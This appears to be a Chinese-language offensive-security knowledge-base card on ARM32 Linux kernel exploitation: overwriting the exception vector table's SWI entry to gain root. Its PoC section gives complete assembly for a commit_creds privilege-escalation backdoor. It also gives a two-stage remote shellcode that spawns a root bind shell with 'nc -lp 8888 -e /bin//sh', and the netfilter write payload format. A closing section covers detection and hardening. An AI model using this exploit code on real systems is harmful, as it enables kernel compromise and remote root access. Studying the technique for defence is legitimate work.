---
id: binary-pwn-kernel-arm-evt-swi-vector-overwrite-privilege-shell
title: ARM 异常向量表（EVT）劫持：用任意内核写原语把 0xffff0008 的 SWI 向量改成跳到 0xffff0020 的后门/两阶段 shellcode，本地提权或远程 bind shell
type: scenario
domain: binary
path: binary/pwn/kernel
technique: arm-exception-vector-table-swi-vector-overwrite-backdoor
tags:
- arm
- arm32
- linux-kernel
- kernel-exploit
- privilege-escalation
- exception-vector-table
- evt
- swi
- shellcode
- arbitrary-write
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1453
  verified_at: '2026-12-21T04:13:44+08:00'
  notes: '已对照译文原文与 6 张截图核对：EVT 0xffff0000 八向量地址表、gdb x/8i 0xffff0000 输出（0xffff0008: ldr pc,[pc,#1040]）、0xffff0020~0xffff01ff 全零/0xffff0200 起有代码、/proc/self/maps 的 fffff000-ffff1000 r-xp [vectors]、本地 exploit 输出 uid=0 与远程 Stage 1/2 bind shell 输出均一致；本地后门与 stage_1/stage_2 汇编、netfilter 9999 端口任意写逻辑与原文代码一致；原文『关于』段的边界（假设内核地址已知、0xffff0020 可能被其它发行版占用、远程劫持 init 进程退出后崩溃、较新内核可能只读映射）已写入卡内；无 CVE、无受影响版本（原文环境 Debian 7 ARMel 3.2.0-4-versatile qemu 属测试环境），未填 affected_versions 正确；原博主/仓库/推特名与原文提及的 wargame 平台名均未入卡。未在本机复跑 PoC。'
url: /docs/binary/pwn/kernel/binary-pwn-kernel-arm-evt-swi-vector-overwrite-privilege-shell/
draft: false
kb_aliases:
- ARM 异常向量表 攻击
- EVT overwrite
- SWI 向量 覆盖
- 0xffff0008 SWI 向量
- 0xffff0000 异常向量表
- vectors 页 劫持
- ARM 内核后门 提权
---

## 一句话结论

32 位 ARM Linux 的高端异常向量表（EVT，基址 0xffff0000）对内核空间可写、对用户空间可执行，是 `[vectors]` 共享页：一旦攻击者手里有任意内核写（what-where）原语，就可以把 SWI 向量 0xffff0008 改成跳转到 EVT 尾部的空闲区 0xffff0020，在那里放后门代码——本地场景做成按 r7 魔数判断的提权 syscall（prepare_kernel_cred/commit_creds），远程场景放两阶段 shellcode（第一阶段恢复原 SWI 向量并把返回地址指向第二阶段 bind shell），从而把任意写升级为内核代码执行/root。

## 原理

- **EVT 是什么**：ARM 的异常向量表相当于 x86 的 IDT。异常发生时 CPU 跳到固定地址的向量项。32 位 ARM Linux 高端向量基址 0xffff0000，每项 4 字节：重置 0xffff0000、未定义指令 0xffff0004、SWI 0xffff0008、预取中止 0xffff000c、数据中止 0xffff0010、保留 0xffff0014、IRQ 0xffff0018、FIQ 0xffff001c。gdb 实测该表内容是一组跳转/加载指令（如 `0xffff0000: svc 0x009f0000`、`0xffff0004: b 0xffff0380`、`0xffff0008: ldr pc, [pc, #1040] ; 0xffff0420`）。
- **为什么值得打**：EVT 在固定地址加载，且**内核可写、用户可执行**（`/proc/self/maps` 中 `fffff000-ffff1000 r-xp [vectors]`，用户态只能执行不能写，内核态可写）；表项偏移固定、攻击者事先知道地址。表后 0xffff0020~0xffff01ff 共约 480 字节全为 0（下一个使用的地址在 0xffff0200），足够放后门。
- **SWI 向量最省事**：所有系统调用都经 0xffff0008，在进程上下文执行；覆盖后每次 syscall 都会先进入攻击者代码。不要覆盖未定义指令向量 0xffff0004——内核用它做浮点指令模拟（硬浮点/软浮点）。
- **本地提权形态**：后门放在 0xffff0020，判断 `r7`（系统调用号寄存器）是否等于魔数 0xb0000000：是则 `prepare_kernel_cred(0)` + `commit_creds()` 提权后 `ldmfd sp!, {r0-r12, pc}^` 回用户态；不是则 `ldr pc, [pc, #980]` 跳回正常 SWI 处理程序，系统调用不受影响。
- **远程形态的两阶段技巧**：远程任意写来自 netfilter 模块（TCP 目的端口 9999 时把报文数据当作 where/len/what 做 memcpy）。stage_1 先在 SWI 上下文执行：`adr lr, stage_2` 把返回地址设成 EVT 里的 stage_2，把 0xffff0008 恢复成原值 0xe59ff410（即 `ldr pc, [pc, #1040]`），恢复寄存器后返回用户态 → 被劫持进程在用户态“恢复执行”到 stage_2（EVT 用户可执行），stage_2 是 `execve("/bin/sh", ["/bin/sh","-c","nc -lp 8888 -e /bin//sh"])` 的 bind shell，随后 exit(99)。这样攻击者不必等某个进程“掉坑”，任一系统调用都会触发。
- **为什么成立**：EVT 是内核数据的“固定地址可执行表”，任何任意写原语（哪怕是极简的 memcpy(where, what, len)）都能写它；而系统调用路径必然经过 SWI 向量，等于内核给攻击者预留了一个已知地址的“钩子”。防御方若把 EVT 页设为只读（grsecurity 的做法）或在较新内核把 vectors 映射为只读，此手法即失效。

## 触发条件

- 32 位 ARM Linux 内核，高向量 EVT 位于 0xffff0000 且对内核写、对用户执行（原文在 Debian 7 ARMel 3.2.0-4-versatile qemu 上验证；原文提示较新/某些内核可能把 EVT 映射为只读）。
- 攻击者已持有任意内核写原语（what-where）：原文给了两个 PoC 模块——字符设备 `copy_from_user(&where)+memcpy(where, what, sizeof(void*))` 的 8 字节任意写；netfilter 模块对 TCP 9999 端口载荷按 `where/len/what` 做 `memcpy(where, what, len)` 的远程任意写。
- 攻击者已知需用到的内核符号地址（prepare_kernel_cred/commit_creds 等；原文假设内核地址已知），且 0xffff0020 区域未被该内核使用。
- 未启用把 EVT 页设只读的加固（grsecurity 等）。

## 利用步骤

1. 确认 EVT 状态：`/proc/self/maps` 看到 `[vectors]` 页（r-xp），gdb `x/8i 0xffff0000` 核对 8 个向量与 0xffff0008 的原值（如 `ldr pc, [pc, #1040]`）；`x/400wx 0xffff001c+4` 确认 0xffff0020~0xffff01ff 为空。
2. 本地：用任意写把后门码写到 0xffff0020（cmp r7,#0xb0000000 → prepare_kernel_cred/commit_creds；否则跳回原 SWI handler），再用一次任意写把 0xffff0008 改成 `b 0xffff0020`。
3. 用户态触发：以 r7=0xb0000000 发起一次 syscall → 内核走 SWI 向量进入后门 → commit_creds 后回用户态，uid=0。
4. 远程：把 stage_1（恢复 SWI 向量、lr=stage_2、返回用户态）和 stage_2（execve 起 `nc -lp 8888 -e /bin//sh`）依次写到 0xffff0020；用 netfilter 任意写把 0xffff0008 改成 `b 0xffff0020`；任意进程下一次系统调用触发 stage_1→stage_2，攻击者连 8888 端口拿到 root 的 bind shell。

## PoC

```asm
; ===== 本地：0xffff0020 处的提权后门（原文代码）=====
;check if magic
    cmp r7, #0xb0000000
    bne exit
elevate:
    stmfd sp!,{r0-r12}
    mov r0, #0
    ldr r3, =0xc0049a00 ; prepare_kernel_cred
    blx r3
    ldr r4, =0xc0049438 ; commit_creds
    blx r4
    ldmfd sp!, {r0-r12, pc}^ ; return to userland
exit:
    ldr pc, [pc, #980] ; go to normal swi handler
```

```asm
; ===== 远程：0xffff0020 处 stage_1 + stage_2（原文代码）=====
stage_1:
    adr lr, stage_2
    push {lr}
    stmfd sp!, {r0-r12}
    ldr r0, =0xe59ff410 ; 0xffff0008 原值 ldr pc, [pc, #1040]
    ldr r1, =0xffff0008
    str r0, [r1]
    ldmfd sp!, {r0-r12, pc}^ ; return to userland (pc = stage_2)
stage_2:
    ldr r0, =0x6e69622f ; /bin
    ldr r1, =0x68732f2f ; /sh
    eor r2, r2, r2      ; 0x00000000
    push {r0, r1, r2}
    mov r0, sp
    ldr r4, =0x0000632d ; -c\x00\x00
    push {r4}
    mov r4, sp
    ldr r5, =0x2d20636e
    ldr r6, =0x3820706c
    ldr r7, =0x20383838 ; "nc -lp 8888 -e /bin//sh"
    ldr r8, =0x2f20652d
    ldr r9, =0x2f6e6962
    ldr r10, =0x68732f2f
    eor r11, r11, r11
    push {r5-r11}
    mov r5, sp
    push {r2}
    eor r6, r6, r6
    push {r0,r4,r5, r6}
    mov r1, sp
    mov r7, #11         ; execve
    swi 0x0
    mov r0, #99
    mov r7, #1          ; exit(99)
    swi 0x0
```

```text
# 远程任意写来源（netfilter 模块 PoC，TCP 目的端口 9999 时）
where = ((void **)tcp_data)[0];          # 载荷前 4 字节 = 目标地址
len   = ((uint8_t *)(tcp_data + 4))[0];  # 下一字节 = 长度
what  = tcp_data + 5;                    # 其后为写入数据
memcpy(where, what, len);
# 利用：发包写 stage_1/stage_2 到 0xffff0020，再写 0xffff0008 = b 0xffff0020
# 结果（原文截图）：[+] Storing shellcode / [+] Overwriting SWI Vector /
#                   [+] Connecting to bind shell -> id: uid=0(root)
```

## 变体与关联

- **本地变体**：任意写来自字符设备的 8 字节 memcpy（where/what 均由用户控制）；提权路径 `prepare_kernel_cred(0)+commit_creds`，魔数 syscall 触发，非魔数调用透明放行。
- **远程变体**：任意写来自 netfilter 模块对端口 9999 TCP 载荷的 memcpy；两阶段 shellcode 返回用户态执行 bind shell，并恢复 SWI 向量避免影响后续 syscall。
- **其它向量**：8 个向量里 SWI 最适合（进程上下文、每次 syscall 都经过）；未定义指令向量被内核浮点模拟占用，不要覆盖。
- **关联**：ARM32 内核（Android）栈溢出 ret2usr 类利用见 `binary-pwn-kernel-android-arm32-proc-write-stack-overflow-ret2usr`；把任意写原语换成内核 UAF/越界写同法可用。
- **附加攻击面（原文提及未深究）**：中断堆栈在多数内存布局中与 EVT 相邻，可结合“中断堆栈溢出”类问题探索。

## 检测与防御

- **加固**：把 EVT 页设为只读（grsecurity 的做法；较新内核也可能默认 vectors 不可从内核写）；开启 KASLR 让内核符号地址不可知（EVT 攻击假设攻击者已知内核地址）。
- **检测**：监控内核内存中 0xffff0000 起 `[vectors]` 页是否被改写（内核完整性检查/内存比对）；Syscall 向量内容与已知镜像对比；异常的内核代码执行导致 root 进程出现（被劫持进程从 vectors 页恢复执行、进程树/内存映射异常）。
- **边界**：该手法依赖“EVT 可写 + 地址固定”，当代 ARM Linux 发行版多已把 vectors 映射为只读或改用其它向量基址，利用前需确认 `/proc/self/maps` 中 `[vectors]` 权限与内核版本；原文的“漏洞模块”仅为演示任意写原语而写，不是真实 CVE。
